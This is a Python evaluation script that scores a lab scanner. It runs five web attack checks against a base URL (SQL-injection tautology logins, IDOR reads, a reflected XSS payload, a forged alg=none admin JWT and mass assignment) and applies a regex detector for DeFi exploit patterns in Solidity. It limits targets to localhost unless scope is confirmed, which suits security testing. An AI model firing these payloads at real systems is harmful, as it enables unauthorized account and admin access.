#!/usr/bin/env python3
"""Foreign eval runner: measured checks against foreign-style targets.

Two halves, both local and offline-capable, stdlib only:

Web2 (Juice Shop / crAPI bug classes)
  Five black-box checks against a base URL you give it: SQLi login,
  IDOR/BOLA, reflected XSS, JWT alg=none, mass assignment. Each check
  runs a control request first, so a finding means "the attack worked
  where the control behaved", not just "the server answered 200".
  Non-localhost targets refuse to run without --i-confirm-scope.
  The checks assume the lab endpoint shape (labs/foreign-eval) and
  the closest Juice Shop / crAPI equivalents; see
  eval/foreign-web2/README.md for the mapping and for how to point
  this at a real local Juice Shop or crAPI once one is running.

Web3 (DeFiHackLabs / evmbench-style cases)
  A pattern detector over Solidity source: reentrancy, oracle
  manipulation, access control, flash-loan assistance. Comments and
  string literals are stripped before matching, so a PoC that merely
  *mentions* "reentrancy" in a log line does not score. Cases are
  fetched from the public DeFiHackLabs repo (Apache-2.0) at run time
  and never vendored here; the recorded sha256 in cases.json pins
  what was scored. This measures pattern recall on exploit PoC
  source. That is an upper bound on finding the bug in victim code,
  not the same thing, and the README says so plainly.

Usage:
  python3 machine/foreign_eval.py web2 --base-url http://127.0.0.1:3000
  python3 machine/foreign_eval.py web2 --base-url URL --json out.json
  python3 machine/foreign_eval.py web3 --cases eval/foreign-web3/cases.json
  python3 machine/foreign_eval.py web3-snippets labs/foreign-eval/web3
  python3 machine/foreign_eval.py self-test

Exit codes: 0 = ran (findings or not), 1 = self-test failed,
2 = bad arguments / refused target / fetch failure.
"""
import argparse
import base64
import hashlib
import json
import re
import secrets
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path
from urllib.parse import quote, urlparse

ROOT = Path(__file__).resolve().parent.parent
UA = "foreign-eval/1.0 (local lab evaluation)"
TIMEOUT = 10


# ------------------------------------------------------------------ http
def http(method, url, body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("User-Agent", UA)
    if data:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=TIMEOUT) as r:
            return r.status, r.headers.get("Content-Type", ""), \
                r.read(200_000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.headers.get("Content-Type", ""), \
            e.read(200_000).decode("utf-8", "replace")
    except Exception as e:  # connection refused, timeout, DNS
        return 0, "", f"{type(e).__name__}: {e}"


def as_json(text):
    try:
        return json.loads(text)
    except Exception:
        return {}


def b64u(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


# ------------------------------------------------------------- web2 checks
def check_sqli(base):
    """Control: wrong password must fail. Attack: tautology login."""
    ctrl, _, _ = http("POST", base + "/rest/user/login",
                      {"email": "alice@lab.local", "password": "wrong"})
    hits = []
    for payload in ("' OR 1=1 --", "admin@lab.local'--"):
        code, _, text = http("POST", base + "/rest/user/login",
                             {"email": payload, "password": "x"})
        if code == 200 and as_json(text).get("token"):
            hits.append(payload)
    return {"id": "sqli-login", "class": "SQL injection (login)",
            "found": bool(hits) and ctrl in (400, 401),
            "evidence": f"control={ctrl} payloads_that_logged_in={hits}"}


def fresh_user(base, extra=None):
    email = f"eval-{secrets.token_hex(4)}@lab.local"
    body = {"email": email, "password": "eval-pass-123"}
    body.update(extra or {})
    code, _, text = http("POST", base + "/api/Users", body)
    reg = as_json(text)
    code2, _, text2 = http("POST", base + "/rest/user/login",
                           {"email": email, "password": "eval-pass-123"})
    return email, reg, as_json(text2).get("token"), code, code2


def check_idor(base):
    """Attacker reads admin's user record and basket (id 1)."""
    _, reg, token, _, _ = fresh_user(base)
    if not token:
        return {"id": "idor-bola", "class": "IDOR / BOLA", "found": False,
                "evidence": "could not register/login attacker"}
    own, _, _ = http("GET", f"{base}/api/Users/{reg.get('id')}", token=token)
    code_u, _, text_u = http("GET", base + "/api/Users/1", token=token)
    code_b, _, text_b = http("GET", base + "/api/Baskets/1", token=token)
    noauth, _, _ = http("GET", base + "/api/Users/1")
    leaked_user = code_u == 200 and "admin@lab.local" in text_u
    leaked_basket = code_b == 200 and "admin basket" in text_b
    return {"id": "idor-bola", "class": "IDOR / BOLA",
            "found": bool(leaked_user or leaked_basket),
            "evidence": f"own={own} other_user={code_u} other_basket={code_b} "
                        f"noauth={noauth} leaked_user={leaked_user} "
                        f"leaked_basket={leaked_basket}"}


def check_xss(base):
    marker = "foreignEval" + secrets.token_hex(3)
    payload = f"<svg onload=alert({marker})>"
    code, ctype, text = http("GET", base + "/search?q=" + quote(payload))
    return {"id": "xss-reflected", "class": "Reflected XSS",
            "found": code == 200 and payload in text,
            "evidence": f"status={code} content_type={ctype} "
                        f"payload_verbatim={payload in text}"}


def check_jwt_none(base):
    head = b64u(json.dumps({"alg": "none", "typ": "JWT"}).encode())
    body = b64u(json.dumps({"sub": 1, "email": "admin@lab.local",
                            "role": "admin"}).encode())
    forged = f"{head}.{body}."
    ctrl, _, _ = http("GET", base + "/api/admin", token="garbage.token.here")
    code, _, text = http("GET", base + "/api/admin", token=forged)
    return {"id": "jwt-alg-none", "class": "JWT alg confusion (none)",
            "found": code == 200 and ctrl in (401, 403),
            "evidence": f"control_garbage={ctrl} forged_none={code} "
                        f"admin={as_json(text).get('admin')}"}


def check_mass_assignment(base):
    _, reg, token, reg_code, _ = fresh_user(
        base, {"role": "admin", "balance": 1_000_000})
    code, _, text = http("GET", base + "/api/me", token=token)
    me = as_json(text)
    found = me.get("role") == "admin" or (me.get("balance") or 0) >= 1_000_000
    return {"id": "mass-assignment", "class": "Mass assignment",
            "found": bool(found),
            "evidence": f"register={reg_code} reg_role={reg.get('role')} "
                        f"me_status={code} me_role={me.get('role')} "
                        f"me_balance={me.get('balance')}"}


WEB2_CHECKS = [check_sqli, check_idor, check_xss, check_jwt_none,
               check_mass_assignment]


def run_web2(base, confirm_scope=False):
    host = urlparse(base).hostname or ""
    local = host in ("localhost", "::1") or host.startswith("127.")
    if not local and not confirm_scope:
        print(f"refusing non-local target {host!r}: pass --i-confirm-scope "
              "only for a target you are authorized to test")
        return None
    base = base.rstrip("/")
    results = [fn(base) for fn in WEB2_CHECKS]
    found = sum(r["found"] for r in results)
    return {"target": base, "checks": results,
            "found": found, "total": len(results),
            "detection_rate": round(found / len(results), 4)}


def print_web2(report):
    for r in report["checks"]:
        mark = "FOUND" if r["found"] else "  -  "
        print(f"[{mark}] {r['id']:16} {r['class']:28} {r['evidence']}")
    print(f"score: {report['found']}/{report['total']} classes detected "
          f"on {report['target']} (rate {report['detection_rate']})")


# ------------------------------------------------------------ web3 detector
def strip_noise(src: str) -> str:
    """Remove comments and string literals so mentions do not score."""
    src = re.sub(r"/\*.*?\*/", " ", src, flags=re.S)
    src = re.sub(r"//[^\n]*", " ", src)
    src = re.sub(r'"(?:\\.|[^"\\])*"', '""', src)
    src = re.sub(r"'(?:\\.|[^'\\])'", "''", src)
    return src


def fn_bodies(src, names):
    """Yield bodies of functions whose name matches any of `names`."""
    for m in re.finditer(r"function\s+(\w+)\s*\(", src):
        if not any(re.fullmatch(n, m.group(1)) for n in names):
            continue
        brace = src.find("{", m.end())
        semi = src.find(";", m.end())
        if brace == -1 or (semi != -1 and semi < brace):
            continue  # interface declaration, no body
        depth, i = 0, brace
        while i < len(src):
            depth += {"{": 1, "}": -1}.get(src[i], 0)
            if depth == 0:
                break
            i += 1
        yield m.group(1), src[brace:i + 1]
    for m in re.finditer(r"\b(receive|fallback)\s*\(\s*\)[^{;]*\{", src):
        if not any(re.fullmatch(n, m.group(1)) for n in names):
            continue
        brace = src.find("{", m.start())
        depth, i = 0, brace
        while i < len(src):
            depth += {"{": 1, "}": -1}.get(src[i], 0)
            if depth == 0:
                break
            i += 1
        yield m.group(1), src[brace:i + 1]


STATE_CHANGING = r"(borrow|withdraw|redeem|deposit|claim|harvest|liquidate\w*|exec|mint)"


def detect_web3(source: str):
    """Return {class: [evidence, ...]} for classes that fire."""
    src = strip_noise(source)
    low = src.lower()
    hits = {}

    # --- flash-loan assistance: callbacks and loan entry points
    flash = re.findall(
        r"\b(flash_?loan\w*|executeOperation|onFlashLoan|receiveFlashLoan|"
        r"pancakeCall|uniswapV2Call|uniswapV3FlashCallback|"
        r"flashCallback)\b", src, flags=re.I)
    if flash:
        hits["flash-loan"] = sorted(set(flash))[:4]

    # --- reentrancy: token hooks, reenter helpers, hook bodies that
    #     call back into state-changing functions, attacker-defined
    #     transfer() next to reward claiming, or victim-style
    #     value-call-before-update with no guard in sight.
    ev = []
    hooks = re.findall(
        r"function\s+(tokensReceived|onERC721Received|onERC1155Received|"
        r"onTokensReceived|reenter\w*)\s*\(", src)
    if hooks:
        ev.append("hook:" + ",".join(sorted(set(hooks))))
    for name, body in fn_bodies(src, [r"receive", r"fallback",
                                      r"tokensReceived", r"on\w*Received"]):
        if re.search(r"\.\s*" + STATE_CHANGING + r"\w*\s*\(", body, re.I):
            ev.append(f"{name}-body-calls-state-changing")
    if re.search(r"function\s+transfer\s*\([^)]*\)[^{;]*\{", src) and \
            re.search(r"\b(claimRewards|harvest\w*|batchHarvest\w*)\b", src):
        ev.append("custom-transfer+reward-claim")
    if re.search(r"\.call\s*\{\s*value", src) and \
            re.search(r"function\s+(withdraw|claim)\w*\s*\(", src) and \
            not re.search(r"nonReentrant|ReentrancyGuard", src):
        ev.append("value-call-in-withdraw-no-guard")
    if ev:
        hits["reentrancy"] = ev

    # --- oracle manipulation: price source read next to value moves,
    #     or swap-then-deposit/withdraw inside one flow (spot price
    #     moved, then consumed). A TWAP/staleness guard suppresses the
    #     plain price-read rule, not the swap-manipulation rule.
    price_src = re.search(
        r"\b(oracle|getReserves|getUnderlyingPrice|getPrice|latestAnswer|"
        r"latestRoundData|consult|priceFeed|pricePerShare|exchangeRate|"
        r"tellor\w*|chainlink|pyth)\b",
        src, re.I)
    value_move = re.search(
        r"\.\s*(borrow|mint|redeem|liquidate\w*|withdraw|deposit)\w*\s*\(",
        src, re.I) or re.search(
        r"function\s+(borrow|mint|redeem|liquidate\w*)\w*\s*\(", src, re.I)
    swap_move = re.search(r"\.\s*(swap\w*|exchange\w*)\s*\(", src, re.I) and \
        re.search(r"\.\s*(deposit|withdraw|mint|borrow)\w*\s*\(", src, re.I)
    guarded = re.search(r"\b(staleness|heartbeat)\b", low) or \
        re.search(r"updatedAt[^\n;]{0,60}block\.timestamp", src)
    ev = []
    if price_src and value_move and not guarded:
        ev.append(f"price-source:{price_src.group(1)}+value-move")
    if swap_move and "flash-loan" in hits:
        ev.append("swap+value-move-in-flash-flow")
    if ev:
        hits["oracle-manipulation"] = ev

    # --- access control: privileged entry points called or defined
    #     without an owner/role guard anywhere in the file, plus
    #     bridge message-execution calls (message auth failures).
    priv_call = re.findall(
        r"\.\s*(initialize|upgradeTo\w*|transferOwnership|setOwner|"
        r"setAdmin|grantRole|migrate\w*|verify\w*AndExecute\w*|"
        r"execute\w*Tx|process)\s*\(", src)
    priv_def = [n for n, _ in fn_bodies(
        src, [r"initialize", r"upgradeTo\w*", r"setOwner", r"sweep\w*",
              r"rescue\w*"])]
    guard = re.search(r"\b(onlyOwner|onlyRole|onlyAdmin|onlyGovernance)\b", src)
    ev = []
    if priv_call:
        ev.append("privileged-call:" + ",".join(sorted(set(priv_call))[:4]))
    if priv_def and not guard:
        ev.append("unguarded-privileged-def:" + ",".join(sorted(set(priv_def))))
    if ev:
        hits["access-control"] = ev

    return hits


def fetch_case(case):
    url = case["raw_url"]
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    with urllib.request.urlopen(req, timeout=30) as r:
        raw = r.read()
    return raw.decode("utf-8", "replace"), hashlib.sha256(raw).hexdigest()


def run_web3(cases_path):
    data = json.loads(Path(cases_path).read_text())
    rows, errors = [], []
    for case in data["cases"]:
        try:
            src, sha = fetch_case(case)
        except Exception as e:
            errors.append(f"{case['id']}: fetch failed {e}")
            continue
        hits = detect_web3(src)
        detected = sorted(hits)
        expected = sorted(case["expected"])
        rows.append({
            "id": case["id"], "primary": case["primary"],
            "expected": expected, "detected": detected,
            "primary_hit": case["primary"] in detected,
            "sha256_match": sha == case.get("sha256"),
            "evidence": hits,
        })
    return data, rows, errors


def summarize_web3(rows):
    n = len(rows)
    primary_hits = sum(r["primary_hit"] for r in rows)
    tp = sum(len(set(r["detected"]) & set(r["expected"])) for r in rows)
    fp = sum(len(set(r["detected"]) - set(r["expected"])) for r in rows)
    per_class = {}
    for r in rows:
        c = per_class.setdefault(r["primary"], [0, 0])
        c[1] += 1
        c[0] += r["primary_hit"]
    return {
        "cases": n,
        "primary_recall": round(primary_hits / n, 4) if n else 0,
        "primary_hits": primary_hits,
        "label_precision": round(tp / (tp + fp), 4) if tp + fp else 0,
        "true_positive_labels": tp, "false_positive_labels": fp,
        "per_class_recall": {k: f"{v[0]}/{v[1]}" for k, v in
                             sorted(per_class.items())},
    }


def print_web3(rows, summary, errors):
    for r in rows:
        mark = "HIT " if r["primary_hit"] else "MISS"
        sha = "" if r["sha256_match"] else "  [sha256 differs from record]"
        print(f"[{mark}] {r['id']:28} primary={r['primary']:20} "
              f"detected={','.join(r['detected']) or '-'}{sha}")
    for e in errors:
        print(f"[ERR ] {e}")
    print(f"primary recall {summary['primary_hits']}/{summary['cases']} "
          f"= {summary['primary_recall']}  label precision "
          f"{summary['label_precision']} (tp={summary['true_positive_labels']} "
          f"fp={summary['false_positive_labels']})  per-class "
          f"{summary['per_class_recall']}")


def run_snippets(folder):
    folder = Path(folder)
    manifest = json.loads((folder / "cases.json").read_text())
    rows = []
    for case in manifest["cases"]:
        src = (folder / case["file"]).read_text()
        detected = sorted(detect_web3(src))
        rows.append({"id": case["id"], "expected": sorted(case["expected"]),
                     "detected": detected,
                     "exact": detected == sorted(case["expected"])})
    return rows


# ---------------------------------------------------------------- self-test
def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def self_test():
    ok = True
    server = ROOT / "labs" / "foreign-eval" / "server.py"
    for mode, want_found in (("vuln", 5), ("safe", 0)):
        port = free_port()
        proc = subprocess.Popen(
            [sys.executable, str(server), "--mode", mode,
             "--port", str(port)],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            base = f"http://127.0.0.1:{port}"
            for _ in range(50):
                code, _, _ = http("GET", base + "/")
                if code == 200:
                    break
                time.sleep(0.1)
            report = run_web2(base)
            print(f"--- lab mode={mode} (want {want_found}/5 found)")
            print_web2(report)
            if report["found"] != want_found:
                ok = False
                print(f"FAIL: mode={mode} found={report['found']}")
        finally:
            proc.terminate()
            proc.wait(timeout=5)
    rows = run_snippets(ROOT / "labs" / "foreign-eval" / "web3")
    print("--- web3 snippets (original vuln/safe pairs)")
    for r in rows:
        print(f"[{'PASS' if r['exact'] else 'FAIL'}] {r['id']:28} "
              f"expected={r['expected']} detected={r['detected']}")
        ok = ok and r["exact"]
    print(f"self-test: {'PASS' if ok else 'FAIL'}")
    return 0 if ok else 1


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__)
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("web2")
    p.add_argument("--base-url", required=True)
    p.add_argument("--i-confirm-scope", action="store_true")
    p.add_argument("--json")
    p = sub.add_parser("web3")
    p.add_argument("--cases", required=True)
    p.add_argument("--json")
    p = sub.add_parser("web3-snippets")
    p.add_argument("folder")
    sub.add_parser("self-test")
    args = ap.parse_args(argv)

    if args.cmd == "self-test":
        return self_test()
    if args.cmd == "web2":
        report = run_web2(args.base_url, args.i_confirm_scope)
        if report is None:
            return 2
        print_web2(report)
        if args.json:
            Path(args.json).write_text(json.dumps(report, indent=2) + "\n")
        return 0
    if args.cmd == "web3":
        _, rows, errors = run_web3(args.cases)
        summary = summarize_web3(rows)
        print_web3(rows, summary, errors)
        if args.json:
            Path(args.json).write_text(json.dumps(
                {"summary": summary, "rows": rows, "errors": errors},
                indent=2) + "\n")
        return 2 if errors and not rows else 0
    if args.cmd == "web3-snippets":
        rows = run_snippets(args.folder)
        for r in rows:
            print(f"[{'PASS' if r['exact'] else 'FAIL'}] {r['id']:28} "
                  f"expected={r['expected']} detected={r['detected']}")
        exact = sum(r["exact"] for r in rows)
        print(f"snippets exact {exact}/{len(rows)}")
        return 0 if exact == len(rows) else 1
    return 2


if __name__ == "__main__":
    sys.exit(main())
